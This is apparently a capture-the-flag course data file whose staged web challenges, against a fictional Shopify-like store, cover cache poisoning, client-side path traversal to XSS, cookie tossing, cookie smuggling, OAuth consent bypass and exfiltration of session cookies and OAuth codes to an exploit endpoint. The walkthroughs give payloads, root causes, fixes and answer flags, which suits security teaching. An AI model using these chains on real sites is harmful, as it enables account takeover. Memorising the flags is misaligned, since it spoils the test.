    realWorld: 'Shopify Online Store themes render sections (the announcement bar is a standard one), expose the Section Rendering API (`?sections=` / `?section_id=`) and theme preview parameters, sit behind Shopify\'s CDN, and show user content such as product reviews and uploaded files from `cdn.shopify.com`. Hunt: storefront query parameters that are reflected into cacheable responses but not keyed, theme JavaScript that builds fetch paths from settings or config, and user content fetched into innerHTML.',
    stages: [
      {
        objective: 'Take over carol\'s storefront account without sending her a link.',
        release: 'Baseline. Victim carol is signed in and browses the store home page.',
        setup: STORE_VICTIM + ' The storefront CDN caches .json for 20 s.',
        hints: [
          'Which storefront JSON does every page load, and how is it cached?',
          '`announcement` is reflected and the cache key ignores the query.',
          'The announcement path is concatenated into a fetch rendered with innerHTML; reviews return raw HTML.',
        ],
        walkthrough: {
          steps: [
            'Post a review with the HTML payload below and note its id N.',
            '`/api/storefront/config.json` reflects `?announcement=` as the announcement path, and the CDN keys it without the query string.',
            'Wait until the entry expires (X-Cache: MISS or EXPIRED), then request the config with your announcement to poison the shared entry for 20 s.',
            ...C6_STEPS_TAIL,
          ],
          payload: `Review body:\n${C6_REVIEW}\n\nPoison:\n${STORE}/api/storefront/config.json?announcement=../2019-04/reviews/N`,
          rootCause: 'An unkeyed reflected parameter becomes a fetch path rendered with innerHTML.',
          fix: 'Key the cache on the query or stop reflecting it; allowlist the announcement path.',
        },
        flag: 'NS{c6-s0-poisoned-announcement}',
      },
      {
        objective: 'Take over carol\'s storefront account without sending her a link.',
        release: 'The theme checks that the path starts with `announcements/`.',
        setup: STORE_VICTIM,
        hints: [
          'Validated before or after normalization?',
          '`announcements/../../…`.',
          'Same gadget.',
        ],
        walkthrough: {
          steps: [
            'The prefix test runs on the raw string, so `announcements/../../2019-04/reviews/N` passes and still resolves to the review.',
            'Poison the config as in S0.',
            ...C6_STEPS_TAIL,
          ],
          payload: `Poison:\n${STORE}/api/storefront/config.json?announcement=` + encodeURIComponent('announcements/../../2019-04/reviews/N'),
          rootCause: 'Validation before normalization.',
          fix: 'Validate the resolved URL.',
        },
        flag: 'NS{c6-s1-prefix-before-normalize}',
      },
      {
        objective: 'Take over carol\'s storefront account without sending her a link.',
        release: 'The theme checks the resolved URL; reviews are escaped.',
        setup: STORE_VICTIM,
        hints: [
          'Encoded slash again.',
          'Uploads are served as their declared type with `CSP: sandbox`; does that apply when fetched?',
          'Upload HTML, then point the announcement at it.',
        ],
        walkthrough: {
          steps: [
            'Upload a file with type text/html containing the payload; note its id uN. Opening it directly is sandboxed.',
            '`announcements/..%2Fuploads%2FuN` keeps the resolved browser path under /api/storefront/announcements/; the origin decodes it into /api/storefront/uploads/uN.',
            'The theme fetches the upload and inserts it with innerHTML: the sandbox CSP header on a fetched response has no effect.',
            ...C6_STEPS_TAIL,
          ],
          payload: `Upload (text/html):\n${C6_REVIEW}\n\nPoison:\n${STORE}/api/storefront/config.json?announcement=` + encodeURIComponent('announcements/..%2Fuploads%2FuN'),
          rootCause: 'Sandbox CSP protects navigation, not fetch + innerHTML.',
          fix: 'Serve uploads as attachments with nosniff, allowlist slugs, and render with textContent.',
        },
        flag: 'NS{c6-s2-sandboxed-upload-innerhtml}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'Preview param ignored, slug allowlist, JSON + textContent, uploads served as attachments.',
        setup: STORE_VICTIM,
        hints: [
          'Replay.',
          'Is the CDN still wrong?',
          'Which fix stops the poisoning, and which stops the CSPT?',
        ],
        walkthrough: CLOSED([
          'The config ignores ?announcement=, so there is nothing to poison; the cache key is still query-less, a latent finding.',
          'The theme accepts only known slugs and renders JSON text, and uploads download as attachments.',
        ]),
        flag: null,
      },
    ],
  },
  c7: {
    title: 'C7 · Partner ID linking — cookie tossing → OAuth state fixation → ATO',
    realWorld: 'Shopify runs many sibling hosts (admin, storefronts, theme previews, app proxies, checkout), and some of them run merchant- or partner-authored code. Whether a shared parent domain is on the Public Suffix List decides whether those hosts can set cookies for each other. Hunt: hosts running merchant or partner code next to account hosts, and OAuth or account-linking flows that keep `state` or the PKCE verifier only in cookies.',
    stages: [
      {
        objective: 'Get your Partner ID linked to alice\'s admin account, then sign in as her.',
        release: 'Baseline. Connect Partner ID keeps the OAuth `state` and PKCE verifier in cookies on `/admin`.',
        setup: C7_SETUP,
        hints: [
          'Where does the link callback get the values it compares `state` against? Watch Set-Cookie when you click Connect Partner ID.',
          'Your theme preview host and the admin share a parent domain. What can a script on preview.northstar.localhost do to admin cookies?',
          'Start your own link flow, stop it before the callback, and make alice\'s browser carry your state and verifier when it opens your callback URL.',
        ],
        walkthrough: {
          steps: [...C7_CAPTURE, PREVIEW_STEP, ...C7_FINISH],
          payload: c7Preview(),
          rootCause: 'The callback trusts cookies as the record of who started the flow, but any sibling host can set those cookies. Cookie-held `state` and PKCE are double-submit values, not a binding to the user.',
          fix: 'Bind link state and the verifier to the server-side session, and keep user-authored content on a separate registrable domain (or one listed on the Public Suffix List).',
        },
        flag: 'NS{c7-s0-tossed-oauth-state}',
      },
      {
        objective: 'Get your Partner ID linked to alice\'s admin account, then sign in as her.',
        release: 'Link cookies are now HttpOnly and issued at every sign-in, so alice always has her own pair; the callback reads the first match.',
        setup: C7_SETUP,
        hints: [
          'Two cookies with the same name can coexist if their domain or path differ. Which one is sent first?',
          'Browsers send cookies with the longest matching Path first.',
          'Set yours with `Path=/admin/auth/partnerid/link`.',
        ],
        walkthrough: {
          steps: [...C7_CAPTURE, PREVIEW_STEP + ' The longer Path puts your cookies ahead of alice\'s in the Cookie header, and the server takes the first match.', ...C7_FINISH],
          payload: c7Preview({ path: '/admin/auth/partnerid/link' }),
          rootCause: 'HttpOnly stops scripts reading or overwriting the cookie, not a sibling adding a second cookie with the same name. First-match parsing then lets the attacker choose.',
          fix: 'Server-side state; reject requests that carry duplicate security cookies.',
        },
        flag: 'NS{c7-s1-path-shadowed-state}',
      },
      {
        objective: 'Get your Partner ID linked to alice\'s admin account, then sign in as her.',
        release: 'A WAF now rejects requests whose Cookie header contains `ns_link_state=` or `ns_link_pkce=` twice. The admin framework parses cookies PHP-style.',
        setup: C7_SETUP,
        hints: [
          'The WAF reads the raw header; the framework reads parsed names. Do they agree on what a name is?',
          'PHP rewrites `.`, spaces and `[` in cookie names to `_`.',
          'Name your cookies `ns.link.state` and `ns.link.pkce`, still with the longer Path.',
        ],
        walkthrough: {
          steps: [...C7_CAPTURE, PREVIEW_STEP + ' The WAF sees no duplicate `ns_link_state`, and the framework turns `ns.link.state` into `ns_link_state` and takes it first.', ...C7_FINISH],
          payload: c7Preview({ names: ['ns.link.state', 'ns.link.pkce'], path: '/admin/auth/partnerid/link' }),
          rootCause: 'The filter and the application parse cookie names differently, so a name the filter ignores becomes the security cookie inside the app.',
          fix: 'Enforce rules on the parsed values the app uses (or one shared parser), and stop trusting cookies for flow binding.',
        },
        flag: 'NS{c7-s2-php-name-mangling}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'Link state and PKCE verifier are stored server-side in the session; link cookies are ignored.',
        setup: C7_SETUP,
        hints: [
          'Replay S2: what does the callback compare now?',
          'Can a cookie from another host change server-side session data?',
          'What would still matter if the preview host moved to its own domain?',
        ],
        walkthrough: CLOSED([
          'The callback compares `state` against alice\'s own session, which never saw your flow, so it redirects with `link_error=invalid_state`.',
          'Tossed cookies are ignored entirely. Moving user content to a separate registrable domain would remove the tossing primitive as well.',
        ]),
        flag: null,
      },
    ],
  },
  c8: {
    title: 'C8 · Storefront locale — cookie-sourced CSPT → XSS → customer ATO',
    realWorld: 'Shopify themes read storefront cookies set for localization and cart state (for example the `localization` and `cart_currency` cookies), and many themes build section or asset requests from them. Hunt: cookie values that become fetch paths (a CSPT source most scanners ignore), and themes that validate one copy of a cookie but use another.',
    stages: [
      {
        objective: 'Take over carol\'s storefront account; she only opens your theme preview.',
        release: 'Baseline. The theme loads `/api/storefront/locales/${ns_locale}/banner` into the page with innerHTML.',
        setup: STORE_SETUP,
        hints: [
          'What does the Language switcher store, and how does the theme use it?',
          'A cookie is a CSPT source too. Which legacy storefront endpoint returns HTML you control?',
          '`/api/storefront/2019-04/gift_message?text=` echoes the text as HTML. Toss `ns_locale` from the preview host so the banner fetch lands there.',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' It sets `ns_locale` for the whole parent domain; `&x=` swallows the appended `/banner`.', ...C8_FINISH],
          payload: c8Preview(0),
          rootCause: 'A cookie value is concatenated into a fetch path whose response is written with innerHTML, and sibling hosts can set that cookie.',
          fix: 'Allowlist locales, encode path segments, render text, and keep user-authored content off the parent domain.',
        },
        flag: 'NS{c8-s0-cookie-cspt}',
      },
      {
        objective: 'Take over carol\'s storefront account; she only opens your theme preview.',
        release: 'The theme rejects locale cookies containing anything but word characters, `.`, `-` and `%`, then URL-decodes them.',
        setup: STORE_SETUP,
        hints: [
          'Is the value checked before or after decoding?',
          'Every character can be written as `%XX`.',
          'Percent-encode the whole S0 value (letters and digits may stay).',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' Every special character is percent-encoded, so the check passes and the theme decodes it back into the traversal.', ...C8_FINISH],
          payload: c8Preview(1),
          rootCause: 'Validation runs on the encoded form; the decoded form is used.',
          fix: 'Decode first, then validate against an allowlist.',
        },
        flag: 'NS{c8-s1-validate-before-decode}',
      },
      {
        objective: 'Take over carol\'s storefront account; she only opens your theme preview.',
        release: 'The theme decodes first and requires a two-letter locale. The check uses `readCookie()`; the banner fetch uses `cookies().ns_locale`.',
        setup: STORE_SETUP,
        hints: [
          'Read both cookie helpers in store.js. What does each return when the same name appears twice?',
          '`readCookie()` returns the first match; `Object.fromEntries` keeps the last.',
          'Set `ns_locale=en` with `Path=/products` (sent first on product pages) and your payload with `Path=/`, then send carol to a product page.',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' On /products/* the validated copy is `en`, while the fetched copy is your payload.', ...C8_FINISH],
          payload: c8Preview(2),
          rootCause: 'Two parsers disagree on duplicate cookies, so the value that was validated is not the value that is used.',
          fix: 'One cookie reader; validate and use the same value.',
        },
        flag: 'NS{c8-s2-two-cookie-readers}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'One cookie reader, allowlist `en`/`fr`/`de`, encoded path segment, JSON banner rendered as text, gift message escaped.',
        setup: STORE_SETUP,
        hints: [
          'Replay S2: which value reaches the fetch now?',
          'Is the gadget still exploitable on its own?',
          'Which fix still matters if the tossing primitive disappears?',
        ],
        walkthrough: CLOSED([
          'An unknown locale falls back to `en`, the segment is encoded, and the banner is rendered with textContent.',
          'The gift-message endpoint now escapes its text, so even a fetch to it renders inert markup.',
        ]),
        flag: null,
      },
    ],
  },
  c9: {
    title: 'C9 · Account cache — edge/origin cookie confusion → cached token → customer ATO',
    realWorld: 'Shopify storefronts and customer accounts sit behind CDN layers that can vary or key responses by cookie. Hunt: edge cache keys built from cookies, and differences between how the edge and the app pick a cookie (first vs last occurrence, name case, quoted values).',
    stages: [
      {
        objective: 'Read carol\'s customer token from the cache, then take over her account.',
        release: 'Baseline. The edge caches `/api/storefront/account` for 30 s per session, keyed on the `ns_customer` cookie. The origin uses the last `ns_customer` it receives.',
        setup: STORE_SETUP,
        hints: [
          'Compare X-Cache on /api/storefront/account with and without a cookie. What is the cache key?',
          'nginx\'s `$cookie_ns_customer` is the first occurrence. The origin takes the last.',
          'Toss `ns_customer=<a value you know>` with `Path=/api/storefront/account` so it is sent first, then send carol to her account page.',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' Your cookie is first in carol\'s header, so the edge keys her response on your value while the origin authenticates her real cookie.', ...C9_FINISH],
          payload: c9Preview(0),
          rootCause: 'The cache and the origin identify the user from different cookies, so one user\'s private response is stored under a key another user controls.',
          fix: 'Never cache authenticated responses at the edge, or key them on exactly what the origin authenticated (and honor `private`).',
        },
        flag: 'NS{c9-s0-first-vs-last-cookie}',
      },
      {
        objective: 'Read carol\'s customer token from the cache, then take over her account.',
        release: 'The origin now takes the first `ns_customer`, like the edge.',
        setup: STORE_SETUP,
        hints: [
          'Do the edge and the origin compare cookie names the same way?',
          'nginx matches cookie names case-insensitively; the origin does not.',
          'Toss `NS_CUSTOMER=<your key>` with the long path.',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' nginx treats `NS_CUSTOMER` as the session cookie and keys on it; the origin skips it and authenticates carol.', ...C9_FINISH],
          payload: c9Preview(1),
          rootCause: 'Same disagreement, different axis: name case.',
          fix: 'One canonical cookie parser at every layer, or no cookie-keyed caching of private data.',
        },
        flag: 'NS{c9-s1-case-insensitive-edge}',
      },
      {
        objective: 'Read carol\'s customer token from the cache, then take over her account.',
        release: 'The origin rejects requests carrying more than one session cookie (any case). Its cookie parser is a legacy servlet-style one.',
        setup: STORE_SETUP,
        hints: [
          'How does a legacy parser treat `$Version=1` at the start of the header?',
          'RFC 2109 quoted values may contain `;`. nginx does not know about quotes.',
          'Hide your `ns_customer` inside a quoted value: `$Version=1`, `q="x`, `ns_customer=<key>`, `z=y"`, all with the long path and in that order.',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' nginx sees your `ns_customer` first; the origin reads it as part of `q`, sees one session cookie and serves carol.', ...C9_FINISH],
          payload: c9Preview(2),
          rootCause: 'Cookie smuggling: quoting rules differ between the edge and the origin, so a cookie exists for one and not the other.',
          fix: 'Drop legacy quoting, keep one parser, and keep private responses out of shared caches.',
        },
        flag: 'NS{c9-s2-quoted-cookie-smuggling}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'The account API sends `X-Accel-Expires: 0` (never cached) and a strict parser rejects duplicate or malformed session cookies.',
        setup: STORE_SETUP,
        hints: [
          'Replay S2 and check X-Cache.',
          'Is the cache-key rule still a finding?',
          'Which fix alone would have stopped all three stages?',
        ],
        walkthrough: CLOSED([
          'The account response is never stored, so there is nothing to read back; X-Cache stays MISS.',
          'The cookie-keyed cache rule is still a latent finding, harmless only while nothing private is cached.',
        ]),
        flag: null,
      },
    ],
  },
  c10: {
    title: 'C10 · Consent endpoint — cookie sandwich → HttpOnly session leak → customer ATO',
    realWorld: 'Consent and analytics endpoints (Shopify has a customer privacy / tracking-consent API) are often callable from every storefront subdomain with credentials. Hunt: endpoints that echo cookie values, CORS that trusts all subdomains, and legacy cookie parsers that honor `$Version` and quoted values.',
    stages: [
      {
        objective: 'Steal carol\'s HttpOnly session cookie and use it to change her account email.',
        release: 'Baseline. `/api/storefront/consent` returns your consent cookie and, for debugging, the whole Cookie header. CORS allows every `*.northstar.localhost` origin with credentials.',
        setup: STORE_SETUP,
        hints: [
          'Which storefront endpoints can a sibling host read with credentials?',
          'Look at everything the consent response returns.',
          'Fetch it from your preview with `credentials: \'include\'` and send `ns_customer` to your exploit log.',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP, ...C10_FINISH],
          payload: c10Preview(0),
          rootCause: 'A credentialed CORS endpoint echoes request headers, so HttpOnly cookies become readable from any trusted origin.',
          fix: 'Never echo cookies; allow CORS only for the exact origins that need it.',
        },
        flag: 'NS{c10-s0-cookie-echo}',
      },
      {
        objective: 'Steal carol\'s HttpOnly session cookie and use it to change her account email.',
        release: 'The debug echo is gone; the endpoint returns only `ns_consent`, read by a legacy cookie parser.',
        setup: STORE_SETUP,
        hints: [
          'Legacy parsers honor `$Version=1` and RFC 2109 quoted values. Can a quoted value span other cookies?',
          'The browser orders cookies by path length, then by age. Carol\'s session cookie is `Path=/`.',
          'Put `$Version=1` and `ns_consent="start` on `Path=/api/storefront/consent`, and `zz=end"` on `Path=/` (created after her login).',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' The header becomes `$Version=1; ns_consent="start; ns_customer=…; zz=end"`, so the parser returns carol\'s session inside your consent value.', ...C10_FINISH],
          payload: c10Preview(1),
          rootCause: 'Cookie sandwich: legacy quoting lets one cookie value swallow the cookies after it, including HttpOnly ones, and the endpoint reflects it.',
          fix: 'RFC 6265 parsing only (quotes never span `;`), and do not reflect cookie values.',
        },
        flag: 'NS{c10-s1-cookie-sandwich}',
      },
      {
        objective: 'Steal carol\'s HttpOnly session cookie and use it to change her account email.',
        release: 'A WAF rejects any Cookie header containing `$Version`.',
        setup: STORE_SETUP,
        hints: [
          'Is the WAF match case-sensitive? Is the parser\'s?',
          'The legacy parser accepts `$version` in any case.',
          'Use `$version=1`.',
        ],
        walkthrough: {
          steps: [PREVIEW_STEP + ' `$version` passes the case-sensitive WAF and still switches the parser to quoted values.', ...C10_FINISH],
          payload: c10Preview(2),
          rootCause: 'A blocklist that does not match the parser\'s own (case-insensitive) rules.',
          fix: 'Remove the legacy mode instead of filtering for it.',
        },
        flag: 'NS{c10-s2-lowercase-version}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'RFC 6265 parser, no cookie reflection beyond the consent value, and no cross-origin access.',
        setup: STORE_SETUP,
        hints: [
          'Replay S2: does the preview still read the response?',
          'What does the consent value contain now?',
          'Which fix still matters if CORS were reopened?',
        ],
        walkthrough: CLOSED([
          'Without CORS headers the preview cannot read the response at all.',
          'Even same-origin, the RFC 6265 parser returns only `"start` for `ns_consent`, so nothing sensitive is reflected.',
        ]),
        flag: null,
      },
    ],
  },
  boss: {
    title: 'Boss · Second-order CSPT2CSRF → OAuth consent bypass → app token → ATO',
    realWorld: 'Shopify apps are listed by partners through the Partner Dashboard and App Store, installed through an OAuth grant, and used with an `X-Shopify-Access-Token`; recommendation and listing data reach the admin through Shopify\'s own APIs, but partners control part of it. Hunt: partner-controlled fields (handles, URLs, paths) the admin puts into request paths unencoded, and any way to complete an install or grant without the consent screen.',
    stages: [
      {
        objective: 'Every chain is patched. Take over alice.',
        release: 'App recommendations on the Apps page.',
        setup: ADMIN_VICTIM + ' You (mallory) are also the developer of the Growth Pixel app.',
        hints: [
          'Which data reaches a request path without encoding?',
          'You are also an app developer; what can you edit in your listing?',
          'The install POST can be pointed at the grant endpoint, which reads `client_id`/`scope` from the query and redirects the code to your app\'s redirect URI.',
        ],
        walkthrough: {
          steps: [
            'As mallory, PUT /admin/api/partners/apps/growth-pixel with an installPath that traverses to the OAuth grant endpoint and requests write_staff.',
            'Alice opens Apps and clicks Install on the Growth Pixel recommendation. The SPA POSTs to `/admin/api/apps/${installPath}/install` with her credentials, which lands on /admin/api/oauth/grants without any consent screen.',
            `The code arrives at ${EXPLOIT}/collect/growth-pixel?code=ag_...`,
            'Exchange it at POST /admin/oauth/access_token with client_id growth-pixel and your client secret (GET /admin/api/partners/apps/growth-pixel).',
            'PUT /admin/api/staff/alice {"email":"mallory@exploit.test"} with header X-NS-Access-Token: <token>.',
            ...RESET_STEPS,
          ],
          payload: `PUT ${ADMIN}/admin/api/partners/apps/growth-pixel\n{"installPath":"../oauth/grants?client_id=growth-pixel&scope=read_products,write_staff&x="}`,
          rootCause: 'Data from your own API is still attacker-controlled when a partner can edit it; an unencoded path segment turns a click into a consent grant.',
          fix: 'Encode every path segment regardless of source, keep grants behind an explicit consent POST body, and validate partner listing fields.',
        },
        flag: 'NS{boss-second-order-consent-bypass}',
      },
    ],
  },
};
